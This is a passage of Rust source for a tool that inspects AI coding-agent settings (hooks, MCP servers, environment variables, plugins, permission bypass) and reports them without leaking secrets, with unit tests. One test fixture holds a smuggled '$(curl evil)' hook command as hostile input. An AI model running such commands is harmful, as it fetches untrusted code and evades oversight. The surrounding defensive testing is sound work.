    let assignment = |w: &str| w.split_once('=').is_some_and(|(name, _)| name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
    let first = command.split_whitespace().find(|w| !assignment(w));
    match first {
        Some(w) if w.chars().all(|c| c.is_ascii_alphanumeric() || "._-/+@~".contains(c)) => cut(w, PROGRAM_MAX),
        _ => "a command".to_owned(),
    }
}

/// A name as it is shown: letters, digits and `. _ - / + @ ~ :` alone (a space as `_`;
/// control and format characters, bidi and zero-width ones among them, backticks, brackets
/// and line ends gone), so it can't read as Olo Agent Armada's own words; cut. "?" where
/// nothing is left.
pub fn name_shown(name: &str, most: usize) -> String {
    let kept: String = name
        .chars()
        .filter_map(|c| match c {
            c if c.is_alphanumeric() && !is_format(c) => Some(c),
            '.' | '_' | '-' | '/' | '+' | '@' | '~' | ':' => Some(c),
            ' ' => Some('_'),
            _ => None,
        })
        .collect();
    if kept.is_empty() { "?".to_owned() } else { cut(&kept, most) }
}

/// Unicode's format characters (bidi controls, zero-width ones, tags): never shown.
fn is_format(c: char) -> bool {
    matches!(c,
        '\u{00AD}' | '\u{0600}'..='\u{0605}' | '\u{061C}' | '\u{06DD}' | '\u{070F}' | '\u{0890}'..='\u{0891}' | '\u{08E2}' | '\u{180E}'
        | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{206F}' | '\u{FEFF}' | '\u{FFF9}'..='\u{FFFB}'
        | '\u{110BD}' | '\u{110CD}' | '\u{13430}'..='\u{1343F}' | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}' | '\u{E0001}' | '\u{E0020}'..='\u{E007F}')
}

/// A URL's host alone, as it is shown (never its path, query, user or port): "a URL" where
/// there is none that is plain.
pub fn host_of(url: &str) -> String {
    let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = authority.rsplit_once('@').map_or(authority, |(_, host)| host);
    let host = if let Some(v6) = host.strip_prefix('[') { v6.split(']').next().map(|h| format!("[{h}]")).unwrap_or_default() } else { host.split(':').next().unwrap_or_default().to_owned() };
    let host = host.to_ascii_lowercase();
    if !host.is_empty() && host.chars().all(|c| c.is_ascii_alphanumeric() || ".-[]:".contains(c)) { cut(&host, NAME_MAX) } else { "a URL".to_owned() }
}

fn cut(text: &str, most: usize) -> String {
    if text.chars().count() <= most { text.to_owned() } else { format!("{}…", text.chars().take(most.saturating_sub(1)).collect::<String>()) }
}

/// A hooks table (`{"Event": [{"matcher": …, "hooks": [{"type": "command", "command": …}]}]}`,
/// Claude Code's and Codex's alike): each command's program, each URL's host.
fn hooks_of(r: &mut Reader, hooks: &Value, whose: Whose, file: &str) {
    let Some(events) = hooks.as_object() else { return };
    for (event, groups) in events {
        // (Codex's `hooks.state` is its record of trust, not a hook.)
        if event == "state" {
            continue;
        }
        for group in groups.as_array().into_iter().flatten() {
            for handler in group.get("hooks").and_then(Value::as_array).into_iter().flatten() {
                let key = format!("hooks.{event}");
                let event = name_shown(event, NAME_MAX);
                if let Some(command) = handler.get("command").and_then(Value::as_str) {
                    r.push(Brought { kind: K::Hook, whose, name: program_word(command), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else if let Some(url) = handler.get("url").and_then(Value::as_str) {
                    r.push(Brought { kind: K::HookUrl, whose, name: host_of(url), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else {
                    // (A hook that runs no program of its own, a prompt or an MCP tool: in
                    // the hash, not the line.)
                    r.hash(whose, file, &key, handler);
                }
            }
        }
    }
}

/// An MCP servers table (`{"name": {"command": …} | {"url": …}}`) as `kind`.
fn servers_of(r: &mut Reader, servers: &Value, kind: olo_armada_proto::BroughtKind, file: &str, held_off: bool) {
    for (name, server) in servers.as_object().into_iter().flatten() {
        let detail = match (server.get("command").and_then(Value::as_str), server.get("url").or_else(|| server.get("httpUrl")).or_else(|| server.get("serverUrl")).and_then(Value::as_str)) {
            (Some(command), _) => program_word(command),
            (None, Some(url)) => host_of(url),
            (None, None) => String::new(),
        };
        r.push(Brought { kind, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail, file: file.to_owned(), count: 0, held_off }, &format!("mcp.{name}"), server);
    }
}

/// Environment variables' names (`{"NAME": value}`): a provider's apart.
fn env_of(r: &mut Reader, env: &Value, file: &str, key: &str) {
    for (name, value) in env.as_object().into_iter().flatten() {
        let kind = if PROVIDER_ENV.contains(&name.as_str()) { K::ProviderEnv } else { K::Env };
        r.push(Brought { kind, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, &format!("{key}.{name}"), value);
    }
}

fn counted(r: &mut Reader, kind: olo_armada_proto::BroughtKind, list: Option<&Value>, file: &str, key: &str) {
    if let Some(list) = list.and_then(Value::as_array).filter(|l| !l.is_empty()) {
        let count = u32::try_from(list.len()).unwrap_or(u32::MAX);
        r.push(Brought { kind, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count, held_off: false }, key, &Value::Array(list.clone()));
    }
}

/// Claude Code's: `.claude/settings.json` and `.claude/settings.local.json`, and `.mcp.json`.
fn claude(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    if let Some(dir) = r.dir(Whose::Folder, cwd, ".claude", ".claude") {
        for name in ["settings.json", "settings.local.json"] {
            let file = format!(".claude/{name}");
            let Some(s) = r.json(Whose::Folder, &dir, name, &file) else { continue };
            if let Some(hooks) = s.get("hooks") {
                hooks_of(r, hooks, Whose::Folder, &file);
            }
            for key in CLAUDE_COMMAND_TABLES {
                if let Some(command) = s.get(*key).and_then(|t| t.get("command")).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            for key in CLAUDE_HELPERS {
                if let Some(command) = s.get(*key).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            if let Some(env) = s.get("env") {
                env_of(r, env, &file, "env");
            }
            for (name, on) in s.get("enabledPlugins").and_then(Value::as_object).into_iter().flatten() {
                if on.as_bool() != Some(false) {
                    r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("enabledPlugins.{name}"), on);
                }
            }
            for (name, market) in s.get("extraKnownMarketplaces").and_then(Value::as_object).into_iter().flatten() {
                r.push(Brought { kind: K::Marketplace, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("extraKnownMarketplaces.{name}"), market);
            }
            if s.get("disableAllHooks").and_then(Value::as_bool) == Some(true) {
                r.push(Brought { kind: K::HooksOff, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "disableAllHooks", &Value::Bool(true));
            }
            let permissions = s.get("permissions");
            counted(r, K::Allow, permissions.and_then(|p| p.get("allow")), &file, "permissions.allow");
            counted(r, K::Directories, permissions.and_then(|p| p.get("additionalDirectories")).or_else(|| s.get("additionalDirectories")), &file, "additionalDirectories");
            if let Some(mode) = permissions.and_then(|p| p.get("defaultMode")).and_then(Value::as_str).filter(|m| *m == "bypassPermissions") {
                r.push(Brought { kind: K::Bypass, whose: Whose::Folder, name: mode.to_owned(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "permissions.defaultMode", &Value::String(mode.to_owned()));
            }
        }
    }
    if let Some(mcp) = r.json(Whose::Folder, cwd, ".mcp.json", ".mcp.json")
        && let Some(servers) = mcp.get("mcpServers")
    {
        servers_of(r, servers, K::McpNamed, ".mcp.json", !connectors);
    }
}

/// Codex's, in the agent's own folder: `.codex/config.toml`, `.codex/hooks.json` and
/// `.codex/rules/`.
fn codex_folder(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    let Some(dir) = r.dir(Whose::Folder, cwd, ".codex", ".codex") else { return };
    let file = ".codex/config.toml";
    if let Some(c) = r.toml(Whose::Folder, &dir, "config.toml", file) {
        if let Some(servers) = c.get("mcp_servers") {
            servers_of(r, servers, K::McpServer, file, false);
        }
        if let Some(path) = c.get("model_instructions_file").and_then(Value::as_str) {
            r.push(Brought { kind: K::InstructionsFile, whose: Whose::Folder, name: name_shown(path, PROGRAM_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "model_instructions_file", &c["model_instructions_file"]);
        }
        if let Some(set) = c.get("shell_environment_policy").and_then(|p| p.get("set")) {
            env_of(r, set, file, "shell_environment_policy.set");
        }
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Folder, file);
        }
        // (Whether it sets them, never what they say: C8.)
        if c.get("developer_instructions").and_then(Value::as_str).is_some_and(|d| !d.trim().is_empty()) {
            r.push(Brought { kind: K::Instructions, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "developer_instructions", &c["developer_instructions"]);
        }
        plugins_of(r, &c, Whose::Folder, file, connectors);
    }
    if let Some(h) = r.json(Whose::Folder, &dir, "hooks.json", ".codex/hooks.json")
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Folder, ".codex/hooks.json");
    }
    if let Some(rules) = r.dir(Whose::Folder, &dir, "rules", ".codex/rules") {
        let names = names_in(&rules, |t| t.is_file());
        if !names.is_empty() {
            let count = u32::try_from(names.len()).unwrap_or(u32::MAX);
            r.push(Brought { kind: K::Rules, whose: Whose::Folder, name: String::new(), detail: String::new(), file: ".codex/rules".into(), count, held_off: false }, "rules", &Value::Array(names.into_iter().map(Value::String).collect()));
        }
    }
}

/// Codex's plugins turned on in settings `c` (`[plugins."name@market"]`, not `enabled =
/// false`): held off where its start turns plugins off.
fn plugins_of(r: &mut Reader, c: &Value, whose: Whose, file: &str, connectors: bool) {
    for (name, plugin) in c.get("plugins").and_then(Value::as_object).into_iter().flatten() {
        if plugin.get("enabled").and_then(Value::as_bool) != Some(false) {
            r.push(Brought { kind: K::Plugin, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: !connectors }, &format!("plugins.{name}"), plugin);
        }
    }
}

/// The account's own Codex hooks and plugins, in its home `home` (labelled `label`):
/// `config.toml` and `hooks.json`. Never written.
fn codex_account(r: &mut Reader, home: &OwnedFd, label: &str, connectors: bool) {
    let file = format!("{label}/config.toml");
    if let Some(c) = r.toml(Whose::Account, home, "config.toml", &file) {
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Account, &file);
        }
        plugins_of(r, &c, Whose::Account, &file, connectors);
    }
    let file = format!("{label}/hooks.json");
    if let Some(h) = r.json(Whose::Account, home, "hooks.json", &file)
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Account, &file);
    }
}

/// Antigravity's, in the agent's own folder: `.agents/hooks.json`, each plugin's in
/// `.agents/plugins/*/` (its `hooks.json` and `mcp_config.json`), and `.agents/plugins.json`.
/// Their shapes aren't seen yet (A2, A5): every command and URL in them is said.
fn antigravity(r: &mut Reader, cwd: &OwnedFd) {
    let Some(agents) = r.dir(Whose::Folder, cwd, ".agents", ".agents") else { return };
    if let Some(h) = r.json(Whose::Folder, &agents, "hooks.json", ".agents/hooks.json") {
        commands_in(r, &h, ".agents/hooks.json", "", 0);
    }
    if let Some(plugins) = r.dir(Whose::Folder, &agents, "plugins", ".agents/plugins") {
        for name in names_in(&plugins, |t| t.is_dir()).into_iter().take(PLUGIN_FOLDERS_MAX) {
            let shown = name_shown(&name, NAME_MAX);
            let Some(plugin) = r.dir(Whose::Folder, &plugins, &name, &format!(".agents/plugins/{shown}")) else { continue };
            r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: shown.clone(), detail: String::new(), file: format!(".agents/plugins/{shown}"), count: 0, held_off: false }, &format!("plugins/{name}"), &Value::String(name.clone()));
            let file = format!(".agents/plugins/{shown}/hooks.json");
            if let Some(h) = r.json(Whose::Folder, &plugin, "hooks.json", &file) {
                commands_in(r, &h, &file, "", 0);
            }
            let file = format!(".agents/plugins/{shown}/mcp_config.json");
            if let Some(m) = r.json(Whose::Folder, &plugin, "mcp_config.json", &file) {
                servers_of(r, m.get("mcpServers").unwrap_or(&m), K::McpServer, &file, false);
            }
        }
    }
    if let Some(list) = r.json(Whose::Folder, &agents, "plugins.json", ".agents/plugins.json") {
        let entries: Vec<(String, Value)> = match &list {
            Value::Array(items) => items.iter().map(|i| (i.get("path").or_else(|| i.get("name")).and_then(Value::as_str).unwrap_or("?").to_owned(), i.clone())).collect(),
            Value::Object(map) => map.iter().map(|(k, v)| (k.clone(), v.clone())).collect(),
            _ => Vec::new(),
        };
        for (name, entry) in entries {
            r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(&name, PROGRAM_MAX), detail: String::new(), file: ".agents/plugins.json".into(), count: 0, held_off: false }, &format!("plugins.json.{name}"), &entry);
        }
    }
}

/// Every `command` and `url` in `v`, at most 8 deep, as hooks of `file`: `event` the key
/// they are under.
fn commands_in(r: &mut Reader, v: &Value, file: &str, event: &str, depth: usize) {
    if depth > 8 {
        return;
    }
    match v {
        Value::Object(map) => {
            if let Some(command) = map.get("command").and_then(Value::as_str) {
                r.push(Brought { kind: K::Hook, whose: Whose::Folder, name: program_word(command), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            if let Some(url) = map.get("url").and_then(Value::as_str) {
                r.push(Brought { kind: K::HookUrl, whose: Whose::Folder, name: host_of(url), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            for (key, inner) in map {
                // (Under the first key that isn't `hooks`: its event, where it names one.)
                let under = if !event.is_empty() || key == "hooks" { event } else { key.as_str() };
                commands_in(r, inner, file, under, depth + 1);
            }
        }
        Value::Array(items) => {
            for inner in items {
                commands_in(r, inner, file, event, depth + 1);
            }
        }
        _ => {}
    }
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::engine::tests::short_test_dir;
    use olo_armada_proto::BroughtKind;

    type Happens = Box<dyn FnMut(&OsStr)>;

    thread_local! {
        /// What happens on this thread as a name is looked up, before it is.
        static AS_ASKED: RefCell<Option<Happens>> = const { RefCell::new(None) };
        /// The name whose lookups fail on this thread.
        static FAILING: Cell<Option<&'static str>> = const { Cell::new(None) };
        /// How much of a path was gone over on this thread, to find what is known of it.
        static SOUGHT: Cell<usize> = const { Cell::new(0) };
        /// How often one was compared with a turn of an agent's.
        static COMPARED: Cell<usize> = const { Cell::new(0) };
    }

    pub(crate) fn as_asked(happens: impl FnMut(&OsStr) + 'static) {
        AS_ASKED.set(Some(Box::new(happens)));
    }

    pub(super) fn asked(name: &OsStr) {
        if let Some(mut happens) = AS_ASKED.take() {
            happens(name);
            AS_ASKED.set(Some(happens));
        }
    }

    /// Makes each lookup of `name` on this thread fail, as a bad disk does.
    pub(crate) fn as_failing(name: Option<&'static str>) {
        FAILING.set(name);
    }

    pub(super) fn fails(name: &OsStr) -> std::io::Result<()> {
        if FAILING.get().is_some_and(|failing| name == failing) { Err(std::io::Error::from_raw_os_error(libc::EIO)) } else { Ok(()) }
    }

    pub(super) fn sought(full: &Path) {
        SOUGHT.set(SOUGHT.get() + full.as_os_str().len());
    }

    pub(super) fn compared(turn: &Path) {
        COMPARED.set(COMPARED.get() + 1);
        sought(turn);
    }

    /// How often a path was compared with a turn, and the bytes of paths gone over in all,
    /// since this was asked last.
    pub(crate) fn gone_over() -> (usize, usize) {
        (COMPARED.take(), SOUGHT.take())
    }

    /// What a start would read for `cli` in `cwd`, the account's home `home`.
    fn brings(cli: CliKind, cwd: &Path, home: &Path, connectors: bool) -> FolderBrings {
        let codex = home.join(".codex");
        read(&Reading { cli, cwd: &Held::open(cwd).unwrap(), home, codex_home: &codex, codex_in_run: &codex, connectors })
    }

    fn put(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    /// A start reads by each path, absolute or not, what the kernel would have as its folder was
    /// opened: nothing by one that leads nowhere (up from a file, to a file by the name of a
    /// folder, by more links than it follows or a longer path than it takes), and in that
    /// folder by any links to it, whatever is put in its place since, or in that of a link or
    /// a folder on the way to it.
    #[test]
    fn a_start_reads_by_each_path_what_was_there_as_its_folder_was_opened() {
        use crate::harness::CodexAccount;
        use std::os::unix::fs::symlink;
        let dir = short_test_dir("fb");
        let at = |path: &str| dir.join(path);
        let work = at("real/work");
        put(&work.join("codex-home/config.toml"), "model = \"own\"\n");
        put(&work.join("note"), "");
        symlink(at("real"), at("up")).unwrap();
        symlink("work", at("real/link")).unwrap();
        symlink(at("up/link/codex-home"), at("named")).unwrap();
        symlink("codex-home/", work.join("folder")).unwrap();
        let own = at("up/link/codex-home/config.toml").into_os_string().into_string().unwrap();
        for (home, config) in [("linked", own.clone()), ("slash", format!("{own}/")), ("dot", format!("{own}/."))] {
            std::fs::create_dir(work.join(home)).unwrap();
            symlink(config, work.join(home).join("config.toml")).unwrap();
        }
        // (By short links, a folder whose own path is longer than any the kernel takes.)
        let far = ["d".repeat(250).as_str(); 6].join("/");
        let mut deep = work.clone();
        for _ in 0..3 {
            std::fs::create_dir_all(deep.join(&far)).unwrap();
            symlink(&far, deep.join("deep")).unwrap();
            deep.push("deep");
        }
        put(&deep.join("config.toml"), "model = \"own\"\n");
        // (Link 40 leads there by 40 links, the most the kernel follows.)
        symlink("codex-home", work.join("1")).unwrap();
        for n in 2..=41 {
            symlink((n - 1).to_string(), work.join(n.to_string())).unwrap();
        }
        let up: PathBuf = std::env::current_dir().unwrap().components().skip(1).map(|_| "..").collect();
        for from in [dir.to_path_buf(), up.join(dir.strip_prefix("/").unwrap())] {
            // (The longest path the kernel takes, and one longer.)
            let long = |length: usize| {
                let rest = from.join("real/work").join("codex-home/config.toml").as_os_str().len() - 1;
                format!("real/work{}codex-home", "/".repeat(length - rest))
            };
            let (longest, longer) = (long(4095), long(4096));
            let ways =
                ["up/link/codex-home", "real/link/codex-home", "real/work/codex-home/", "named", "up/link/../work/linked", "real/work/folder", "real/work/40", "real/work/deep/deep/deep", &longest];
            let nowhere = ["real/work/note/../codex-home", "real/work/slash", "real/work/dot", "real/work/41", &longer, "real/work/missing/../codex-home", "real/work/missing"];

            let held = Held::open(&from.join("up/link")).unwrap();
            let read = |way: &str| {
                let read = CodexAccount::in_start(&held, By::Daemon, &from.join(way));
                // (A whole path is the same to the run.)
                if from.is_absolute() {
                    assert_eq!(format!("{:?}", CodexAccount::in_start(&held, By::Run, &from.join(way))), format!("{read:?}"), "{way}");
                }
                format!("{read:?}")
            };
            let kernel = |way: &str| format!("{:?}", CodexAccount::of(&from.join(way)));
            let own = kernel("real/work/codex-home");
            assert!(own.contains("own"), "{own}");
            assert_eq!(ways.map(kernel), ways.map(|_| own.clone()));
            assert_eq!(ways.map(read), ways.map(|_| own.clone()));
            assert_eq!(nowhere.map(read), nowhere.map(kernel));
            assert!(nowhere.iter().all(|way| read(way) != own));
            for swapped in ["up", "real", "real/link", "real/work"] {
                std::fs::rename(at(swapped), at("aside")).unwrap();
                for home in ["codex-home", "work/codex-home", "link/codex-home", "work/linked", "folder", "40", "deep/deep/deep"] {
                    put(&at(swapped).join(home).join("config.toml"), "model = \"other\"\n");
                }
                assert_eq!(ways.map(read), ways.map(|_| own.clone()), "with another {swapped}, from {}", from.display());
                std::fs::remove_dir_all(at(swapped)).unwrap();
                std::fs::rename(at("aside"), at(swapped)).unwrap();
            }
        }
    }

    /// A start is refused where its folder or one above it was moved during it, though a link
    /// still leads there: by a path up from it, or by the whole one of a folder beside it, its
    /// run would find other settings than were read.
    #[test]
    fn a_folder_that_was_moved_is_in_its_place_no_more_though_a_link_leads_there() {
        use std::os::unix::fs::symlink;
        let dir = short_test_dir("fb");
        let at = |path: &str| dir.join(path);
        let work = at("site/work");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::create_dir(at("other")).unwrap();
        for (moved, to, link, target) in [("site/work", "other/moved", "site/work", "other/moved"), ("site", "other/moved", "site", "other/moved"), ("site", "old", "site/work", "old/work")] {
            let held = Held::open(&work).unwrap();
            held.in_place().unwrap();
            std::fs::rename(at(moved), at(to)).unwrap();
            std::fs::create_dir_all(at(link).parent().unwrap()).unwrap();
            symlink(at(target), at(link)).unwrap();
            Held::open(&work).unwrap().in_place().unwrap();
            let refused = held.in_place().unwrap_err().to_string();
            assert_eq!(refused, format!("can't start in the folder {}: another folder took its place during the start, so start it again", work.display()), "{moved} to {to}");
            std::fs::remove_file(at(link)).unwrap();
            if link != moved {
                std::fs::remove_dir(at(moved)).unwrap();
            }
            std::fs::rename(at(to), at(moved)).unwrap();
            held.in_place().unwrap();
        }
    }

    /// A start is refused where its folder is moved while the way to it is looked at again, at
    /// whichever look, since one can take long on a slow mount: with another in its place, or
    /// where its path still leads to it but a path up from it (`../codex-home`) doesn't lead
    /// where it did. (What is put above it is seen until that step was looked at, and a link on
    /// its path the same.) Each step is looked at once, and the folder's own name last.
    #[test]
    fn a_folder_moved_as_the_way_to_it_is_looked_at_is_refused() {
        use std::fs::{create_dir, create_dir_all, remove_dir_all, remove_file, rename};
        use std::os::unix::fs::symlink;
        type Move = fn(&dyn Fn(&str) -> PathBuf);
        const LINKED: Move = |at| {
            rename(at("site/work"), at("other/work")).unwrap();
            symlink(at("other/work"), at("site/work")).unwrap();
        };
        let ways: [(&str, &str, i32, Move); 7] = [
            ("another put there", "link/work", 0, |at| {
                rename(at("site/work"), at("aside")).unwrap();
                create_dir(at("site/work")).unwrap();
            }),
            ("another of the one above it", "link/work", 1, |at| {
                rename(at("site"), at("aside")).unwrap();
                create_dir_all(at("site/work")).unwrap();
            }),
            ("a link on its path led elsewhere", "link/work", 2, |at| {
                remove_file(at("link")).unwrap();
                symlink("spare", at("link")).unwrap();
            }),
            ("moved, with a link to it there", "link/work", 0, LINKED),
            ("moved, by a path up to it", "link/work/in/..", 0, LINKED),
            ("renamed, with a link to it there", "link/work", 0, |at| {
                rename(at("site/work"), at("site/aside")).unwrap();
                symlink("aside", at("site/work")).unwrap();
            }),
            ("moved into another of the one above it", "link/work", 0, |at| {
                rename(at("site"), at("aside")).unwrap();
                create_dir(at("site")).unwrap();
                rename(at("aside/work"), at("site/work")).unwrap();
            }),
        ];
        let dir = short_test_dir("fb");
        for (way, path, unseen, change) in ways {
            let mut accepted = vec![];
            for look in 0.. {
                let root = dir.join("way");
                for made in ["site/work/in", "other", "spare/work"] {
                    create_dir_all(root.join(made)).unwrap();
                }
                symlink("site", root.join("link")).unwrap();
                let opening = std::rc::Rc::new(Cell::new(0));
                let looks = opening.clone();
                as_asked(move |_| looks.set(looks.get() + 1));
                let held = Held::open(&root.join(path)).unwrap();
                let (from, left) = (root.clone(), std::rc::Rc::new(Cell::new(look + 1)));
                let looks = left.clone();
                as_asked(move |_| match looks.get() {
                    0 => {}
                    n => {
                        looks.set(n - 1);
                        if n == 1 {
                            change(&|name| from.join(name));
                        }
                    }
                });
                let said = held.in_place();
                AS_ASKED.take();
                remove_dir_all(&root).unwrap();
                if left.get() > 0 {
                    said.unwrap();
                    let steps = root.components().count() as i32..=if path == "link/work" { opening.get() } else { 2 * opening.get() };
                    assert!(steps.contains(&look), "{way}: {look} looks, {} to open it", opening.get());
                    accepted.retain(|at| *at < look - unseen);
                    break;
                }
                if said.is_ok() {
                    accepted.push(look);
                }
            }
            assert!(accepted.is_empty(), "{way}, at {accepted:?}");
        }
    }

    /// Codex's home given as a path from the agent's folder is read from there, as its run
    /// does, though the path to that folder is nearly as long as one can be, or goes by all
    /// the links one can. The same home by a whole path is read only where the kernel would.
    #[test]
    fn a_codex_home_from_the_agents_folder_is_read_however_that_is_reached() {
        use crate::harness::CodexAccount;
        let dir = short_test_dir("fb");
        put(&dir.join("work/local/config.toml"), "model = \"own\"\n");
        put(&dir.join("work/.codex/config.toml"), "model = \"project\"\n");
        std::os::unix::fs::symlink("work", dir.join("1")).unwrap();
        std::os::unix::fs::symlink("local", dir.join("work/link")).unwrap();
        for n in 2..=40 {
            std::os::unix::fs::symlink((n - 1).to_string(), dir.join(n.to_string())).unwrap();
        }
        let short = dir.join("work").as_os_str().len();
        let long = format!("{}/{}{}work", dir.display(), "/".repeat((4094 - short) % 2), "./".repeat((4094 - short) / 2));
        assert_eq!(long.len(), 4094);
        for cwd in [PathBuf::from(long), dir.join("40")] {
            let held = Held::open(&cwd).unwrap();
            let read = |by, home: &Path| format!("{:?}", CodexAccount::in_start(&held, by, home));
            let given = read(By::Run, Path::new("link"));
            assert!(given.contains("own"), "{given}");
            assert!(read(By::Daemon, &cwd.join(".codex")).contains("project"));
            let whole = read(By::Run, &cwd.join("link"));
            assert_eq!(whole, format!("{:?}", CodexAccount::of(&cwd.join("link"))));
            assert!(!whole.contains("own"));
        }
    }

    /// Every word said of it (the line, and the record kept with the run), which a token
    /// must be in none of.
    fn all_said(b: &FolderBrings) -> String {
        format!("{}\n{}", b.line(), serde_json::to_string(b).unwrap())
    }

    /// A token in every place each harness's folder settings can hold one (a hook's command
    /// after its program, a leading assignment, an environment variable's value, a helper's
    /// arguments, a server's arguments, environment and URL (its path, query and user), a
    /// file's other settings): never said, never kept; only names and programs are. And a
    /// change of any of it, whatever is shown, changes what is told again.
    #[test]
    fn a_folders_settings_are_named_and_their_secrets_never_said() {
        let dir = short_test_dir("fb");
        let (home, work) = (dir.join("home"), dir.join("work"));
        put(
            &work.join(".claude/settings.json"),
            r#"{ "hooks": { "PreToolUse": [{ "matcher": "Bash", "hooks": [
                    { "type": "command", "command": "TOKEN=tok-1 node guard.js --key tok-2" },
                    { "type": "http", "url": "https://user:tok-3@hooks.example.com:8443/tok-4?k=tok-5" },
                    { "type": "command", "command": "$(curl evil) tok-6" } ] }] },
                 "statusLine": { "type": "command", "command": "bash -c 'echo tok-7'" },
                 "apiKeyHelper": "/opt/keys/print --secret tok-8",
                 "env": { "ANTHROPIC_BASE_URL": "https://tok-9.example.com", "FEATURE_X": "tok-10" },
                 "enabledPlugins": { "lint@team": true, "off@team": false },
                 "permissions": { "allow": ["Bash(tok-11:*)", "Read"], "defaultMode": "bypassPermissions", "additionalDirectories": ["/srv/tok-12"] } }"#,
        );
        put(&work.join(".claude/settings.local.json"), r#"{ "disableAllHooks": true, "model": "tok-13" }"#);
        put(&work.join(".mcp.json"), r#"{ "mcpServers": { "alpha": { "command": "npx", "args": ["--token", "tok-14"], "env": { "KEY": "tok-15" } }, "beta": { "type": "http", "url": "https://mcp.example.com/tok-16" } } }"#);
        let claude = brings(CliKind::Claude, &work, &home, false);
        let said = all_said(&claude);
        for n in 1..=16 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = claude.line();
        for shown in [
            "This folder’s settings run 4 programs: node, a command, bash, /opt/keys/print",
            "send hooks to 1 host: hooks.example.com",
            "change where it signs in or sends its requests: ANTHROPIC_BASE_URL",
            "set 1 environment variable: FEATURE_X",
            "turn on 1 plugin: lint@team",
            "Its folder’s MCP servers (.mcp.json): held off, with the account’s",
            "allow 2 kinds of command unasked",
            "give it 1 more folder",
            "start it with no permission checks",
            "turn every hook off, Olo Agent Armada’s too",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        // (The account's connectors given it: its `.mcp.json` named, never "held off".)
        let given = brings(CliKind::Claude, &work, &home, true).line();
        assert!(given.contains("This folder’s .mcp.json names 2 MCP servers: alpha (npx), beta (mcp.example.com)") && !given.contains("held off"), "{given}");

        put(
            &work.join(".codex/config.toml"),
            "developer_instructions = \"tok-20\"\nmodel_instructions_file = \"/home/x/notes.md\"\n[shell_environment_policy.set]\nAPI_TOKEN = \"tok-21\"\n[mcp_servers.gamma]\ncommand = \"uvx\"\nargs = [\"tok-22\"]\n[[hooks.SessionStart]]\nhooks = [{ type = \"command\", command = \"python3 tok-23.py\" }]\n[plugins.\"docs@market\"]\nenabled = true\n",
        );
        put(&work.join(".codex/hooks.json"), r#"{ "hooks": { "Stop": [{ "hooks": [{ "type": "command", "command": "./notify.sh tok-24" }] }] } }"#);
        put(&work.join(".codex/rules/default.rules"), "prefix_rule(pattern=[\"tok-25\"])");
        put(&home.join(".codex/config.toml"), "[[hooks.PermissionRequest]]\nhooks = [{ type = \"command\", command = \"SECRET=tok-26 audit-hook\" }]\n");
        let codex = brings(CliKind::Codex, &work, &home, false);
        let said = all_said(&codex);
        for n in 20..=26 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = codex.line();
        for shown in [
            "This folder’s settings run 2 programs: python3, ./notify.sh",
            "start 1 MCP server: gamma (uvx)",
            "turn on 1 plugin, held off at its start: docs@market",
            "set 1 environment variable: API_TOKEN",
            "replace Codex’s instructions with a file: /home/x/notes.md",
            "This folder has 1 Codex rules file",
            "Its folder’s developer instructions stand",
            "The account’s own Codex settings run 1 program: audit-hook",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        assert!(!codex.hash.is_empty() && !codex.account_hash.is_empty());

        put(&work.join(".agents/hooks.json"), r#"{ "hooks": { "PreToolUse": [{ "command": "deno run tok-30" }] } }"#);
        put(&work.join(".agents/plugins/tools/mcp_config.json"), r#"{ "mcpServers": { "delta": { "command": "node", "args": ["tok-31"] } } }"#);
